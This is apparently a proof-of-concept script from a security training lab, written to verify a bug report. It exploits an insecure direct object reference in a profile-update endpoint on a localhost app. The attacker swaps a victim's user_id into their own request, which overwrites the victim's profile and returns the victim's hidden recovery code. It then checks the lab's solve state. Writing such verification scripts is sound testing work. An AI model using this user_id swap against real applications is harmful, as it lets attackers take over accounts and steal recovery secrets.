#!/usr/bin/env python3
"""PoC for bug 1: profile-update IDOR (BOLA) — POST /profile/update trusts the
client-supplied user_id form field with no ownership check, and echoes the
full updated user record (including the hidden recovery code) back to the
caller.

Faithful to the report's trigger steps:
  1. Log in as the attacker; capture the attacker's profile-update request
     data (user_id + name/phone) from /profile, as a proxy capture would.
  2. Log in as the victim (the report uses a second browser); record the
     victim's user_id the same way; log out.
  3. Log in as the attacker again; POST /profile/update with the attacker's
     field values but the victim's user_id swapped in.
  4. Verify: the response echoes the victim's hidden recovery code (starts
     with OHE_9dd2a2_), the victim's record now carries the attacker's
     identity, the victim's own profile page shows the overwrite, and
     .labstate.json marks bug 1 solved_server=true.
"""
import http.cookiejar
import json
import os
import re
import sys
import urllib.parse
import urllib.request

LAB_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ATTACKER = ("elena.rossi@harborworks.example", "demo1234")
VICTIM = ("nora.whitaker@harborworks.example", "demo1234")
PREFIX = "OHE_9dd2a2_"


def read_port():
    tracker = os.path.join(LAB_DIR, "tracker.md")
    if os.path.exists(tracker):
        text = open(tracker).read()
        m = re.search(r"Main app port:\s*(\d+)", text)
        if m:
            return int(m.group(1))
    if len(sys.argv) > 1:
        return int(sys.argv[1])
    raise SystemExit(
        "Could not read Main app port from tracker.md; pass the port as argv[1].")


def make_opener():
    """A fresh cookie jar per identity — mirrors the report's two browsers."""
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(opener, url):
    with opener.open(url, timeout=10) as resp:
        return resp.status, resp.read().decode("utf-8", errors="replace")


def post_form(opener, url, fields):
    data = urllib.parse.urlencode(fields).encode("utf-8")
    req = urllib.request.Request(url, data=data)
    with opener.open(req, timeout=10) as resp:
        return resp.status, resp.read().decode("utf-8", errors="replace")


def login(opener, base, email, password):
    post_form(opener, f"{base}/login", {"email": email, "password": password})
    status, body = get(opener, f"{base}/dashboard")
    if status != 200 or "<h1>Dashboard</h1>" not in body:
        raise SystemExit(f"FAIL: login for {email} did not reach the dashboard")


def capture_profile(opener, base):
    """GET /profile and pull the hidden user_id + current name/phone — exactly
    what capturing the profile-update form request would reveal."""
    status, body = get(opener, f"{base}/profile")
    if status != 200:
        raise SystemExit(f"FAIL: GET /profile returned HTTP {status}")
    uid = re.search(r'name="user_id" value="(\d+)"', body)
    name = re.search(r'name="fullName" value="([^"]*)"', body)
    phone = re.search(r'name="phone" value="([^"]*)"', body)
    if not (uid and name):
        raise SystemExit("FAIL: could not capture profile form fields")
    return {
        "user_id": uid.group(1),
        "fullName": name.group(1),
        "phone": phone.group(1) if phone else "",
    }


def main():
    port = read_port()
    base = f"http://127.0.0.1:{port}"
    print(f"[poc1] target {base}")

    # Step 1 — attacker captures their own profile-update request data.
    attacker = make_opener()
    login(attacker, base, *ATTACKER)
    attacker_data = capture_profile(attacker, base)
    print(f"[poc1] attacker captured: user_id={attacker_data['user_id']} "
          f"name={attacker_data['fullName']!r} phone={attacker_data['phone']!r}")

    # Step 2 — victim logs in (second browser in the report); record victim id.
    victim = make_opener()
    login(victim, base, *VICTIM)
    victim_data = capture_profile(victim, base)
    print(f"[poc1] victim captured: user_id={victim_data['user_id']} "
          f"name={victim_data['fullName']!r}")
    if victim_data["user_id"] == attacker_data["user_id"]:
        raise SystemExit("FAIL: victim id equals attacker id — wrong accounts")

    # Step 3 — attacker swaps the victim's user_id into their own request.
    status, body = post_form(attacker, f"{base}/profile/update", {
        "user_id": victim_data["user_id"],
        "fullName": attacker_data["fullName"],
        "phone": attacker_data["phone"],
    })
    if status != 200:
        raise SystemExit(f"FAIL: POST /profile/update returned HTTP {status}")
    try:
        data = json.loads(body)
    except json.JSONDecodeError:
        raise SystemExit(f"FAIL: response is not JSON: {body[:200]}")
    user = data.get("user") or {}
    code = user.get("recovery_code", "")
    print(f"[poc1] response echoed: id={user.get('id')} "
          f"name={user.get('name')!r} recovery_code={code!r}")

    # Check (a) — the victim's secret appears and carries the lab prefix.
    if not code.startswith(PREFIX):
        raise SystemExit(f"FAIL: recovery_code missing or wrong prefix: {code!r}")

    # Check (b) — the victim's record now carries the attacker's identity.
    if user.get("name") != attacker_data["fullName"]:
        raise SystemExit(
            f"FAIL: victim name not overwritten: {user.get('name')!r}")

    # Step 4 — victim refreshes their profile; the overwrite is visible.
    status, vbody = get(victim, f"{base}/profile")
    marker = f'id="profile-name-cell">{attacker_data["fullName"]}<'
    if status != 200 or marker not in vbody:
        raise SystemExit(
            "FAIL: victim's profile page does not show the overwritten name")
    print("[poc1] victim's profile page confirms the overwrite")

    # Check (c) — server-side solve state.
    labstate_path = os.path.join(LAB_DIR, ".labstate.json")
    with open(labstate_path) as f:
        state = json.load(f)
    solved = state.get("bugs", {}).get("1", {}).get("solved_server")
    if solved is not True:
        raise SystemExit(f"FAIL: .labstate.json bug 1 solved_server={solved!r}")

    print(f"[poc1] PASS — victim profile overwritten via user_id swap; secret "
          f"{PREFIX}... echoed in response; bug 1 solved_server=true")


if __name__ == "__main__":
    main()